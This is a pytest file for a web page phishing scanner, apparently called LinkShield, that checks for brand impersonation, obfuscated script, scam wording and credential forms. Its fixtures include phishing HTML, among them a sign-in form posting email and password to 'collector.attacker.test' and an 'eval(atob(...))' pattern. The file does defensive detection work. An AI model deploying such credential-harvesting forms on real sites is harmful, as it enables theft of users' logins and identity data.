"""Focused tests for static page security signal integration."""

import pytest

from app.services import static_page_security as service


def _fetch(html: str):
    """Return a minimal safe-fetch result without making a network request."""
    from app.services.safe_website_fetcher import FetchResult
    return FetchResult(
        requested_url="https://example.com/",
        final_url="https://example.com/",
        status_code=200,
        content_type="text/html",
        html=html,
        redirect_chain=(),
    )


def test_flags_sensitive_credentials_sent_to_an_external_domain(monkeypatch):
    html = """
    <title>Account sign in</title>
    <form action="https://collector.attacker.test/receive" method="post">
      <input type="email" name="email">
      <input type="password" name="password">
    </form>
    """
    monkeypatch.setattr(service, "fetch_public_html", lambda url: _fetch(html))

    result = service.inspect_public_page("https://example.com/")

    assert result.status == "available"
    assert any(
        item["category"] == "credential_form" and item["severity"] == "medium"
        for item in result.findings
    )


def test_flags_password_form_with_correlated_domain_evidence(monkeypatch):
    html = '<form method="post"><input type="password" name="password"></form>'
    monkeypatch.setattr(service, "fetch_public_html", lambda url: _fetch(html))

    result = service.inspect_public_page(
        "https://example.com/",
        corroborated_domain=True,
    )

    assert any(
        item["category"] == "credential_form" and item["severity"] == "high"
        for item in result.findings
    )


def test_flags_untrusted_brand_claim_in_page_identity(monkeypatch):
    html = "<title>PayPal secure account</title><h1>PayPal login</h1>"
    monkeypatch.setattr(service, "fetch_public_html", lambda url: _fetch(html))

    result = service.inspect_public_page("https://example.com/")

    assert any(item["category"] == "brand_impersonation" for item in result.findings)


def test_does_not_flag_official_brand_domain_claim(monkeypatch):
    html = "<title>Microsoft account</title><h1>Microsoft login</h1>"
    fetched = _fetch(html)
    fetched = type(fetched)(
        requested_url=fetched.requested_url,
        final_url="https://www.microsoft.com/",
        status_code=fetched.status_code,
        content_type=fetched.content_type,
        html=fetched.html,
        redirect_chain=fetched.redirect_chain,
    )
    monkeypatch.setattr(service, "fetch_public_html", lambda url: fetched)

    result = service.inspect_public_page("https://www.microsoft.com/")

    assert not any(item["category"] == "brand_impersonation" for item in result.findings)


def test_flags_conflicting_protected_brand_claims_in_title_and_heading(monkeypatch):
    html = "<title>PayPal account</title><h1>Microsoft account</h1>"
    monkeypatch.setattr(service, "fetch_public_html", lambda url: _fetch(html))

    result = service.inspect_public_page("https://example.com/")

    assert any(item["category"] == "page_identity" for item in result.findings)


def test_detects_inline_obfuscation_patterns_without_execution(monkeypatch):
    html = "<script>eval(atob('Y29kZQ=='));</script>"
    monkeypatch.setattr(service, "fetch_public_html", lambda url: _fetch(html))

    result = service.inspect_public_page("https://example.com/")

    assert any(item["category"] == "script_obfuscation" for item in result.findings)


def test_ignores_external_scripts_and_ordinary_inline_scripts(monkeypatch):
    html = """
    <script src="https://cdn.example.net/app.js"></script>
    <script>const greeting = "hello";</script>
    """
    monkeypatch.setattr(service, "fetch_public_html", lambda url: _fetch(html))

    result = service.inspect_public_page("https://example.com/")

    assert not any(item["category"] == "script_obfuscation" for item in result.findings)


def test_fetch_failure_is_unavailable_not_a_phishing_finding(monkeypatch):
    monkeypatch.setattr(
        service,
        "fetch_public_html",
        lambda url: (_ for _ in ()).throw(service.SafeFetchError("blocked")),
    )

    result = service.inspect_public_page("https://example.com/")

    assert result.status == "unavailable"
    assert result.findings == ()



@pytest.mark.parametrize(
    ("reason", "expected_message"),
    [
        ("dns_lookup_failed", "LinkShield could not find the website."),
        ("connection_timeout", "The website did not respond in time."),
        ("tls_error", "LinkShield could not verify the website's secure connection."),
        ("unsupported_content", "The website did not provide a page format LinkShield can check."),
        ("access_blocked", "The website did not allow LinkShield to view its page."),
        ("redirect_restricted", "The website redirected in a way LinkShield could not safely follow."),
        ("response_too_large", "The website page was too large for LinkShield to check safely."),
        ("scanner_error", "LinkShield could not complete this page check because of an internal problem."),
    ],
)
def test_unavailable_page_keeps_reason_and_plain_language_message(
    monkeypatch, reason, expected_message
):
    """Different failures receive clear messages and never become threat findings."""
    monkeypatch.setattr(
        service,
        "fetch_public_html",
        lambda url: (_ for _ in ()).throw(
            service.SafeFetchError("internal detail must not be shown", reason=reason)
        ),
    )

    result = service.inspect_public_page("https://example.com/")

    assert result.status == "unavailable"
    assert result.unavailable_reason == reason
    assert result.unavailable_message == expected_message
    assert result.findings == ()
    assert "internal detail" not in result.unavailable_message


def test_external_identity_form_is_reported_as_sensitive_collection(monkeypatch):
    """An unrelated destination receiving identity details is a warning."""
    html = """
    <form action="https://collector.example/submit" method="post">
      <label for="passport">Passport number</label>
      <input id="passport" name="passport_number">
    </form>
    """
    from types import SimpleNamespace
    from app.services import static_page_security as service

    monkeypatch.setattr(
        service, "fetch_public_html",
        lambda url: SimpleNamespace(html=html, final_url="https://example.com/"),
    )

    result = service.inspect_public_page("https://example.com/")

    assert any(
        item["category"] == "credential_form"
        and "different domain" in item["description"]
        for item in result.findings
    )

def test_pressure_and_deceptive_action_copy_produces_supporting_finding(monkeypatch):
    """Urgency alone is ignored; urgency plus an action request is recorded."""
    from types import SimpleNamespace
    from app.services import static_page_security as service

    html = """
    <html><head><title>Account notice</title></head>
    <body><h1>Act now</h1>
    <p>Your account will be closed unless you verify your account immediately.</p>
    </body></html>
    """
    monkeypatch.setattr(
        service, "fetch_public_html",
        lambda url: SimpleNamespace(html=html, final_url="https://example.com/"),
    )

    result = service.inspect_public_page("https://example.com/")

    assert any(item["category"] == "scam_behavior" for item in result.findings)


def test_ordinary_urgency_copy_alone_is_not_flagged(monkeypatch):
    """A deadline phrase without a sensitive action does not create a warning."""
    from types import SimpleNamespace
    from app.services import static_page_security as service

    html = "<p>Sale ends today. Browse our seasonal collection.</p>"
    monkeypatch.setattr(
        service, "fetch_public_html",
        lambda url: SimpleNamespace(html=html, final_url="https://example.com/"),
    )

    result = service.inspect_public_page("https://example.com/")

    assert not any(item["category"] == "scam_behavior" for item in result.findings)


def test_external_newsletter_email_form_is_not_flagged(monkeypatch):
    """An ordinary email signup sent to a mailing provider is not phishing evidence."""
    from types import SimpleNamespace

    html = """
    <form action="https://mail.example.net/subscribe" method="post">
      <label>Email address <input type="email" name="email"></label>
      <button type="submit">Subscribe</button>
    </form>
    """
    monkeypatch.setattr(
        service, "fetch_public_html",
        lambda url: SimpleNamespace(html=html, final_url="https://example.com/"),
    )

    result = service.inspect_public_page("https://example.com/")

    assert not any(item["category"] == "credential_form" for item in result.findings)


def test_external_payment_form_is_a_warning_without_brand_corroboration(monkeypatch):
    """A third party payment processor alone is not treated as a confirmed scam."""
    from types import SimpleNamespace

    html = """
    <form action="https://payments.example.net/checkout" method="post">
      <label>Card number <input type="text" name="card_number"></label>
    </form>
    """
    monkeypatch.setattr(
        service, "fetch_public_html",
        lambda url: SimpleNamespace(html=html, final_url="https://example.com/"),
    )

    result = service.inspect_public_page("https://example.com/")

    external_findings = [
        item for item in result.findings
        if item["category"] == "credential_form"
    ]
    assert external_findings
    assert all(item["severity"] == "medium" for item in external_findings)
